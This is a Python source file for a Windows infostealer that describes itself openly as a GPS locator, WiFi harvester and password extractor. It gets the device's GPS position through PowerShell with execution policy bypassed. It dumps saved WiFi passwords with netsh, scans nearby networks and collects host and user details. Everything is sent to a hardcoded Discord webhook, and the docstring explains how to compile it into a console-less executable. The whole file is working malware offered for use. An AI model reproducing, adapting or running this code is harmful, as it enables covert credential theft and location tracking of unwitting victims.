"""
GPS Locator + WiFi Harvester + Password Extractor
Grabs: GPS coordinates, saved WiFi passwords, nearby networks, IP geolocation
Sends everything to Discord webhook.

Usage: python locator.py
Compile to EXE: pyinstaller --onefile --noconsole locator.py
"""

import os
import json
import subprocess
import socket
import requests
from datetime import datetime

DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1515469201253597316/6-n6qSvzEK8btF3fY34yDFnPDfisXhiQNkf_ngAkUmkUaRidYjlmykP5HgXQIZoAaFf4"

def run_command(cmd):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, encoding="utf-8", errors="ignore", timeout=15)
        return result.stdout.strip()
    except:
        return ""

def get_gps():
    ps = """
    Add-Type -AssemblyName System.Device
    $geo = New-Object System.Device.Location.GeoCoordinateWatcher
    $geo.Start()
    $start = Get-Date
    while ($geo.Status -ne 'Ready' -and ((Get-Date) - $start).TotalSeconds -lt 10) {
        Start-Sleep -Milliseconds 500
    }
    if ($geo.Status -eq 'Ready') {
        $pos = $geo.Position
        @{latitude=$pos.Location.Latitude;longitude=$pos.Location.Longitude;accuracy=$pos.Location.HorizontalAccuracy;altitude=$pos.Location.Altitude;timestamp=$pos.Timestamp.ToString('o')} | ConvertTo-Json
    } else {
        '{"error":"GPS not available"}'
    }
    """
    output = run_command(f'powershell -NoProfile -ExecutionPolicy Bypass -Command "{ps}"')
    try:
        return json.loads(output)
    except:
        return {"error": "GPS failed"}

def get_ip_geo():
    try:
        resp = requests.get("http://ip-api.com/json/?fields=query,country,countryCode,city,regionName,zip,lat,lon,isp,org,timezone", timeout=10)
        return resp.json()
    except:
        return {"error": "IP lookup failed"}

def get_saved_wifi():
    wifi = []
    profiles = run_command("netsh wlan show profiles")
    if not profiles:
        return wifi
    names = []
    for line in profiles.split("\n"):
        if ":" in line and "All User Profile" in line:
            n = line.split(":")[-1].strip()
            if n:
                names.append(n)
    for name in names:
        details = run_command(f'netsh wlan show profile name="{name}" key=clear')
        password = ""
        auth = ""
        enc = ""
        for line in details.split("\n"):
            if "Authentication" in line and ":" in line:
                auth = line.split(":")[-1].strip()
            if "Cipher" in line and ":" in line:
                enc = line.split(":")[-1].strip()
            if "Key Content" in line and ":" in line:
                password = line.split(":")[-1].strip()
        wifi.append({"ssid": name, "password": password or "(open)", "auth": auth, "encryption": enc})
    return wifi

def get_nearby_wifi():
    networks = []
    output = run_command("netsh wlan show networks mode=bssid")
    if not output:
        return networks
    current = {}
    for line in output.split("\n"):
        line = line.strip()
        if line.startswith("SSID") and ":" in line:
            parts = line.split(":", 1)
            if len(parts) > 1:
                current["ssid"] = parts[1].strip()
        if "Authentication" in line and ":" in line:
            current["auth"] = line.split(":")[-1].strip()
        if "Encryption" in line and ":" in line:
            current["enc"] = line.split(":")[-1].strip()
        if "Signal" in line and ":" in line:
            current["signal"] = line.split(":")[-1].strip()
        if "BSSID" in line and ":" in line:
            current["bssid"] = line.split(":", 1)[-1].strip()
            if "ssid" in current:
                networks.append(dict(current))
            current = {}
    return networks

def get_system_info():
    hostname = socket.gethostname()
    try:
        private_ip = socket.gethostbyname(hostname)
    except:
        private_ip = "unknown"
    username = os.environ.get("USERNAME", "unknown")
    return {"hostname": hostname, "username": username, "private_ip": private_ip, "time": datetime.now().strftime("%Y-%m-%d %H:%M:%S")}

def send(msg):
    if len(msg) > 2000:
        for i in range(0, len(msg), 1900):
            try:
                requests.post(DISCORD_WEBHOOK, json={"content": msg[i:i+1900]}, timeout=10)
            except:
                pass
    else:
        try:
            requests.post(DISCORD_WEBHOOK, json={"content": msg}, timeout=10)
        except:
            pass

def main():
    send("🔍 **Starting Location + WiFi Scan...**")

    sys_info = get_system_info()
    gps = get_gps()
    ip_geo = get_ip_geo()
    saved = get_saved_wifi()
    nearby = get_nearby_wifi()

    loc = "📍 **Location Report**\n```\n"
    loc += f"Hostname : {sys_info['hostname']}\n"
    loc += f"User     : {sys_info['username']}\n"
    loc += f"Local IP : {sys_info['private_ip']}\n"
    loc += f"Time     : {sys_info['time']}\n\n"
    if "latitude" in gps:
        loc += "=== GPS (Device) ===\n"
        loc += f"Latitude  : {gps['latitude']:.6f}\n"
        loc += f"Longitude : {gps['longitude']:.6f}\n"
        loc += f"Accuracy  : {gps.get('accuracy', '?')}m\n"
        loc += f"Altitude  : {gps.get('altitude', '?')}m\n"
    else:
        loc += f"GPS: {gps.get('error', 'none')}\n"
    if "city" in ip_geo:
        loc += "\n=== IP Geolocation ===\n"
        loc += f"Public IP  : {ip_geo.get('query', '?')}\n"
        loc += f"Location   : {ip_geo.get('city', '?')}, {ip_geo.get('regionName', '?')}, {ip_geo.get('country', '?')}\n"
        loc += f"ISP        : {ip_geo.get('isp', '?')}\n"
    loc += "```"
    if "latitude" in gps:
        loc += f"\n🗺️ https://www.google.com/maps?q={gps['latitude']},{gps['longitude']}"
    send(loc)

    if saved:
        msg = "🔑 **Saved WiFi Passwords**\n```\n"
        for net in saved:
            msg += f"SSID: {net['ssid']}\n"
            msg += f"Pass: {net['password']}\n"
            msg += f"Auth: {net['auth']} | Enc: {net['encryption']}\n\n"
        msg += "```"
        send(msg)

    if nearby:
        msg = "📡 **Nearby WiFi Networks**\n```\n"
        for net in nearby[:15]:
            msg += f"{net.get('ssid', '?')[:25]} | {net.get('signal', '?')} | {net.get('bssid', '?')} | {net.get('auth', '?')}\n"
        msg += "```"
        send(msg)

    send(f"✅ **Scan Complete** — {len(saved)} saved networks, {len(nearby)} nearby networks")

if __name__ == "__main__":
    main()